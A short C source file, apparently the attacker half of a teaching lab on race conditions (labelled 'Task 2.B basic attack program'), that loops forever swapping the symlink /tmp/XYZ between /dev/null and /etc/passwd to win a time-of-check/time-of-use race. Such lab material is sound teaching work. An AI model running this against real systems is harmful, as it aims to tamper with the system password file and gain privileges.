#include <unistd.h>

/* 任务 2.B 基础版攻击程序:在 /dev/null 与 /etc/passwd 之间反复切换链接 */
int main()
{
    while (1) {
        unlink("/tmp/XYZ"); symlink("/dev/null",   "/tmp/XYZ");
        usleep(100);
        unlink("/tmp/XYZ"); symlink("/etc/passwd", "/tmp/XYZ");
        usleep(100);
    }
    return 0;
}
